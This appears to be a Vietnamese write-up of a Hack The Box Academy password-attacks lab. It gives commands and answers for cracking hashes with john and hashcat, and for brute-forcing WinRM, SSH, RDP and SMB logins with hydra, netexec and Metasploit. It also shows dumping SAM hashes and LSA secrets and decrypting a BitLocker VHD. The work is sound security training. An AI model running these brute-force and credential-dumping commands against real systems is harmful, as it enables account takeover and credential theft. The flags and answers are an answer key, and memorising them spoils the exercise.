# Lời giải — Password Attacks

### Q1: What is the SHA1 hash for `Academy#2025`?

Ta tìm mã hash `SHA1` của từ khóa `Academy#2025`

> **Đáp án:** `750fe4b402dc9f91cedf09b652543cd85406be8c`

---

### Q2: Use single-crack mode to crack r0lf's password.

Do đã biết password hash của r0lf, mình sẽ dán thông tin này vào file passwd để tiến hành john ripper file đấy

![information](./images/pic1.jpg)

lệnh: `echo 'r0lf:$6$ues25dIanlctrWxg$nZHVz2z4kCy1760Ee28M1xtHdGoy0C2cYzZ8l2sVa1kIa8K9gAcdBP.GI6ng/qA4oaMrgElZ1Cb9OeXO4Fvy3/:0:0:Rolf Sebastian:/home/r0lf:/bin/bash' > passwd`

![information](./images/pic2.jpg)

từ file password hash, mình sẽ dùng lệnh: `john --single passwd` để tiến hành single crack file này

![get](./images/pic3.jpg)

`john --show passwd` để xem đáp án

> **Đáp án:** `NAITSABES`

---

### Q3: Use wordlist-mode with rockyou.txt to crack the RIPEMD-128 password.

Ban đầu, tiến hành lưu thông tin password hash vào 1 file  
lệnh: `echo '193069ceb0461e1d40d216e32c79c704' > hash.txt`

![save](./images/pic4.jpg)

Tiếp đến, mình sẽ dùng bộ từ điển `rockyou` để tiến hành giải mã hash  
Câu lệnh: `john --format=ripemd-128 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`

![solve](./images/pic5.jpg)

Lấy đáp án

![answer](./images/pic6.jpg)

> **Đáp án:** `50cent`

---

### Q4: Use a dictionary attack to crack the first password hash. (Hash: e3e3ec5831ad5e7288241960e5d4fdb8)

Trong bài này, mình sẽ tiếp tục sử dụng bộ từ điển `rockyou` để giải password hash:  
câu lệnh: `hashcat -a 0 -m 0 e3e3ec5831ad5e7288241960e5d4fdb8 /usr/share/wordlists/rockyou.txt`

![rockyou](./images/pic7.jpg)

Lấy đáp án: 

![answer](./images/pic8.jpg)

> **Đáp án:** `crazy!`

---

### Q5: Use a dictionary attack with rules to crack the second password hash. (Hash: 1b0556a75770563578569ae21392630c)

Ở bài này, ta cần phải cấu hình thêm cả `rules` trong hashcat thì mới giải được, mình sẽ liệt kê các `rules` hiện có trong hashcat và xem thử cái nào phù hợp: 
Lệnh: `ls -l /usr/share/hashcat/rules`

![find](./images/pic9.jpg)

`rules` mà mình sẽ dùng trong hashcat là: `best66.rule`  
Dựa như password hash đã cung cấp, mình sẽ chạy câu lệnh kết hợp bộ từ điển `rockyou.txt` và `best66.rule` để lấy đáp án  
Câu lệnh: `hashcat -a 0 -m 0 1b0556a75770563578569ae21392630c /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule`

![command](./images/pic10.jpg)

Chạy lệnh rồi lấy đáp án: 

![answer](./images/pic11.jpg)

> **Đáp án:** `c0wb0ys1`

---

### Q6: Use a mask attack to crack the third password hash. (Hash: 1e293d6912d074c0fd15844d803400dd)

Do đã được gợi ý rằng password sẽ là:  
Bắt dầu bằng chữ cái viết hoa  
Sau đó là 4 chữ cái viết thường  
Tiếp đến là 1 con số  
Tiếp đến là 1 ký tự đặc biệt  
mình sẽ dùng lệnh: `hashcat -a 3 -m 0 1e293d6912d074c0fd15844d803400dd '?u?l?l?l?l?d?s'` để lấy password 

![answer](./images/pic12.jpg)

> **Đáp án:** `Mouse5!`

---

### Q7: What is Mark's password?

![answer](./images/hint.jpg)

Từ gợi ý của đề bài, mình sẽ tạo 1 file tên: `wordlist.txt` bao gồm những từ mà mình đoán có thể xuất hiện trong mật khẩu

![answer](./images/pic13.jpg)

Tiếp đến, tạo 1 file `rule` về các số có thể xuất hiện

![answer](./images/pic14.jpg)

Chạy lệnh: `hashcat --force wordlist.txt -r custom.rule --stdpit | awk 'length($0) >= 12' > dapan.txt`

![answer](./images/pic15.jpg)

Vậy ta đã tìm ra đáp án

> **Đáp án:** `Baseball1998!`

---

### Q8: What is Mark's password?

Đầu tiên ta thực hiện tải folder zip về rồi tiến hành `unzip`

![unzip](./images/pic16.jpg)

Sau khi `unzip`, ta nhận được file `Confidential.xlsx`  
Tiếp đến, ta sẽ tiến hành trích xuất chuỗi băm mật khẩu từ file này  
Câu lệnh: `python3 /usr/share/john/office2john.py Confidential.xlsx > hihi.hash`

![hash](./images/pic17.jpg)

Mình sẽ sử dụng bộ từ điển `rockyou.txt` để bắt đầu tìm mật khẩu của file `hihi.hash`  
Lệnh: `john --wordlist=/usr/share/wordlists/rockyou.txt hihi.hash`

![get_pass](./images/pic18.jpg)

Như vậy, mình đã tìm ra được mật khẩu của file excel này là: `beethoven`

> **Đáp án:** `beethoven`

---

### Q9: Run the above target then navigate to http://ip:port/download, then extract the downloaded file. Inside, you will find a password-protected VHD file. Crack the password for the VHD and submit the recovered password as your answer.

Ban đầu, tiến hành tải file zip rồi giải nén: 

![unzip](./images/pic19.jpg)

Sau khi giải nén, ta được file `Private.vhd` đây là 1 ổ đĩa ảo mà ta cần mật khẩu của nó, khi lấy được mật khẩu, ta truy cập vào ổ đĩa ảo này thì sẽ có `flag`  
Sử dụng lệnh: `bitlocker2john -i Private.vhd > Private.hashes` để trích xuất chuỗi băm mật khẩu của file này

![unzip](./images/pic20.jpg)

Thử xem nội dung của file `Private.hashes` là file chứa mã băm mật khẩu

![unzip](./images/pic21.jpg)

Như vậy, ta đã có mã băm mật khẩu, từ đây mình sẽ sử dụng bộ từ điển `rockyou.txt` để tiến hành tìm ra mật khẩu  
Lệnh: `hashcat -a 0 -m 22100 <PASSWORD HASH> /usr/share/wordlists/rockyou.txt` 

![unzip](./images/pic22.jpg)

![answer](./images/pic23.jpg)

Như vậy mật khẩu là: `francisco`

> **Đáp án:** `francisco`

---

### Q10: Mount the BitLocker-encrypted VHD and enter the contents of flag.txt as your answer.

Để lấy được `flag`, mình sẽ phải tận dụng password vừa lấy được  
Như ta đã biết, `Private.vhd` là file chứa ổ đĩa ảo, trong đấy có những thư mục hay file, để truy cập được vào ổ đĩa ảo này thì ta phải mount nó ra 1 folder trống  
Mình sẽ tiến hành tạo 2 folder để tiến hành `mount` nội dung trong ổ đĩa đó về  
`/mnt/bitlocker` là nơi để tạo ra 1 ổ đĩa ảo thô đã giải mã  
`/mnt/decrypted` là nơi để đọc hệ thống tệp tin trong ổ đĩa ảo đó trông qua dữ liệu thô đã giải mã trong `/mnt/bitlocker`

![new_folder](./images/pic24.jpg)

Mình sẽ chạy lệnh `lsblk` để liệt kê các phân vùng để nhận diện chính xác rồi đưa vào `/mnt/bitlocker`

![check](./images/pic25.jpg)

Như vậy, `Private.vhd` được gắ vào hệ thống ở thiết bị `loop0p1`  
Chạy các lệnh:  
Lệnh: `sudo dislocker /dev/loop0p1 -ufrancisco -- /mnt/bitlocker` để tiến hành giải mã dữ liệu thô  
Lệnh: `sudo mount -o loop /mnt/bitlocker/dislocker-file /mnt/decrypted` để tiến hành `mount` về để đọc nội dung  
lệnh: `ls -la /mnt/decrypted` xem các thư mục, file hiện có trong ổ đĩa 

![check](./images/pic26.jpg)

Lấy đáp án: 

![answer](./images/pic27.jpg)

> **Đáp án:** `43d95aeed3114a53ac66f01265f9b7af`

---

### Q11: Find the user for the WinRM service and crack their password. Then, when you log in, you will find the flag in a file there. Submit the flag you found as the answer.

Ta tải file zip về rồi giải nén sẽ được 2 file là `username.list` `password.list`

![new_folder](./images/pic28.jpg)

Mình sẽ dùng công cụ `netexec` để thử từng `username.list` với `password.list`  
Chạy lệnh: `netexec winrm <IP> -u username.list -p password.list`

![new_folder](./images/pic29.jpg)

Công cụ thử từng trường hợp: 

![new_folder](./images/pic30.jpg)

Sau 1 hồi đợi tìm ra tài khoản, mình đã tìm được:  
`username: john`  
`password: november`  
Mình sẽ dùng công cụ `evel-winrm` để khai tài khoản, mật khẩu này vào cmd của máy nạn nhân  
Chạy lệnh: `evil-winrm <IP> -u john -p november`

![new_folder](./images/pic31.jpg)

Như vậy mình đã truy cập được vào thư mục user của john, từ đây mình chỉ cần di chuyển giữa các thư mục rồi lấy đáp án 

![answer](./images/pic32.jpg)

> **Đáp án:** `HTB{That5Novemb3r}`

---

### Q12: Find the user for the SSH service and crack their password. Then, when you log in, you will find the flag in a file there. Submit the flag you found as the answer.

Vẫn dựa theo file `username` và `password` được cung cấp đấy, lần này mình sẽ dùng công cụ `hydra` để thực hiện `bruteforce` tìm ra tài khoản đăng nhập vào phương thức `ssh`  
Chạy lệnh: `hydra -L username.list -p password.list ssh://<IP>`

![answer](./images/pic33.jpg)

Sau 1 hồi đợi phần mềm `hydra` thực hiện `bruteforce` mình đã tìm ra tên đăng nhập và tài khoản là:  
`username: dennis`  
`password: rockstar`

![answer](./images/pic34.jpg)

Mình sẽ dùng thông tin này để đăng nhập bằng giao thức `SSH` 

![answer](./images/pic35.jpg)

Từ đây, chỉ cần tìm flag trong các thư mục

![answer](./images/pic36.jpg)

> **Đáp án:** `HTB{Let5R0ck1t}`

---

### Q13: Find the user for the RDP service and crack their password. Then, when you log in, you will find the flag in a file there. Submit the flag you found as the answer.

Tương tự như ở bài trước, mình sẽ dùng công cụ hydra, nhưng lần này chúng ta sẽ thực hiện `bruteforce` tìm ra tài khoản đăng nhập được bằng phương thức `RDP`  
Chạy lệnh: `hydra -L username.list -P password.list rdp://<IP>`

![bruteforce](./images/pic37.jpg)

Sau 1 hồi đợi `bruteforce` mình đã tìm ra thông tin tài khoản:  
`username: chris`  
`password: 789456123`

![bruteforce](./images/pic38.jpg)

Mình sẽ tiến hành kết nối với máy chủ theo phương thức `rdp`:  
Lệnh: `xfreerdp /v:<IP> /u:chris /p:789456123`

![bruteforce](./images/pic39.jpg)

flag nằm ở ngay màn hình Desktop:

![bruteforce](./images/pic40.jpg)

> **Đáp án:** `HTB{R3m0t3DeskIsw4yT00easy}`

---

### Q14: Find the user for the SMB service and crack their password. Then, when you log in, you will find the flag in a file there. Submit the flag you found as the answer.

Ở đây, mình có thử `bruteforce` bằng phần mềm `hydra` nhưng không được do phiên bản `SMB` này không tương thích với công cụ nên đã bị lỗi

![bruteforce](./images/pic41.jpg)

Mình sẽ nghĩ thử theo hướng khác, công cụ `Metasploit` cũng có hỗ trợ `bruteforcing`, mình sẽ thử tìm xem có module nào liên quan đến `smb_login` rồi sử dụng 

![bruteforce](./images/pic42.jpg)

Mình sẽ sử dụng module số 0, Tiến hành cài đặt các options trong module để chuẩn bị thực hiện `bruteforcing`:  
Lệnh: `set USER_FILE username.list`  
Lệnh: `set PASS_FILE password.list`  
Lệnh: `set RHOSTS <IP>`

![prepare](./images/pic43.jpg)

Sau 1 hồi chờ đợi thì mình đã tìm được tài khoản: 
`username: john`  
`password: november`

![prepare](./images/pic44.jpg)

Mình dùng tên đăng nhập và mật khẩu này để kết nối tới địa chỉ IP bằng giao thức SMB: 
Lệnh: `smbclient -L //<IP> -U john` để xem có những thư mục nào tồn tại

![prepare](./images/check.jpg)

Ta thấy có thư mục `CASSIE`, mình sẽ vào thư mục này !!!

![prepare](./images/pic45.jpg)

Mình đã thử liệt kê các files và cố lấy flag nhưng không được, có lẽ tài khoản này không có quyền  
Sau thử quay lại bước đầu rồi chạy `bruteforcing` trên `metasploit` để tìm thêm các tài khoản khác thì mình đã tìm được:  
`username: cassie`  
`password: 12345678910`

![prepare](./images/pic46.jpg)

Đăng nhập bằng tài khoản này thì đã lấy được flag và xem nội dung bên trong folders 

![prepare](./images/pic47.jpg)

> **Đáp án:** `HTB{S4ndM4ndB33}`

---

### Q15: Use the credentials provided to log into the target machine and retrieve the MySQL credentials. Submit them as the answer. (Format: <username>:<password>)

Dựa theo username và password đã cung cấp, mình sẽ tiến hành `SSH` vào máy nạn nhân  
Lệnh: `ssh sam@<IP>` rồi nhập `password: B@tm@n2022!`

![bruteforce](./images/pic48.jpg)

Như vậy mình đã đăng nhập thành công  
Chạy lệnh: `grep -rn "SQL"` để tìm xem ``MYSQL` ở đâu

![bruteforce](./images/pic49.jpg)

Như vậy ta đã tìm thấy chính xác thư mục chứa thông tin  

![bruteforce](./images/pic50.jpg)

Di chuyển đến thư mục rồi lấy đáp án

> **Đáp án:** `superdba:admin`

---

### Q16: Where is the SAM database located in the Windows registry? (Format: ****\***)

Dựa theo như thông tin bài đọc, ta biết được:  
`HKLM/SAM` là nơi chứa password hashes của các người dùng  
`HKLM/SYSTEM` chứa system boot key  
`HKLM/SECURITY` chứa những thông tin nhạy cảm ví dụ như thông tin đăng nhập miền (DCC2), mật khẩu dạng văn bản gốc, khóa DPAPI, ...

> **Đáp án:** `HKLM\SAM`

---

### Q17: Apply the concepts taught in this section to obtain the password to the ITbackdoor user account on the target. Submit the clear-text password as the answer.

Ở đây, nhiệm vụ của ta là phải tìm ra được mật khẩu của tài khoản `ITbackdoor`, do đã có `IP` `username: Bob` và mật khẩu của người dùng `Bob` mình sẽ tiến hành dùng công cụ netexec để tìm ra những `password hash` có trong máy chủ  
Chạy lệnh: `netexec smb <IP> --local-auth -u Bob -p 'HTB_@cademy_stdnt!' --sam`

![bruteforce](./images/pic51.jpg)

Như vậy, ta đã tìm ra được password hash của `ITbackdoor`, ta sẽ dùng công cụ `hashcat` và bộ từ điển `rockyou.txt` để giải mã password hash này  
Đầu tiên, cần lưu mã hash này vào 1 file .txt riêng  
Chạy lệnh: `hashcat -m 1000 DAPAN.txt /usr/share/wordlists/rockyou.txt` để tiến hành giải mã hash

![bruteforce](./images/pic52.jpg)

Sau 1 hồi đợi giải mã hash ta đã tìm được đáp án:

![bruteforce](./images/pic53.jpg)

> **Đáp án:** `matrix`

---

### Q18: Dump the LSA secrets on the target and discover the credentials stored. Submit the username and password as the answer. (Format: username:password, Case-Sensitive)

Mình vẫn sẽ dùng công cụ `netexec` để trích xuất các `lsa`  
Chạy lệnh: `netexec smb <IP> --local-auth -u Bob -p 'HTB_@cademy_stdnt!' --lsa`  
câu lệnh này giống ở question 17 nhưng ở đây sự khác biệt là mình thay cờ `sam` thành cờ `lsa`

![bruteforce](./images/pic54.jpg)

Như vậy ta đã tìm ra được 2 cái LSA secret, đáp án là cái dưới cùng

> **Đáp án:** `frontdesk:Password123`

---

### Q19: What is the name of the executable file associated with the Local Security Authority Process?

Tên tệp thực thi là `lsass.exe` nó có vai trò là thực thi các chính sách bảo mật của Windows, xử lý quá trình đăng nhập của người dùng, tạo mã thông báo truy cập, quản lý dữ liệu xác thực nhạy cảm (có LSA secrets) trong bộ nhớ Ram

> **Đáp án:** `lsass.exe`















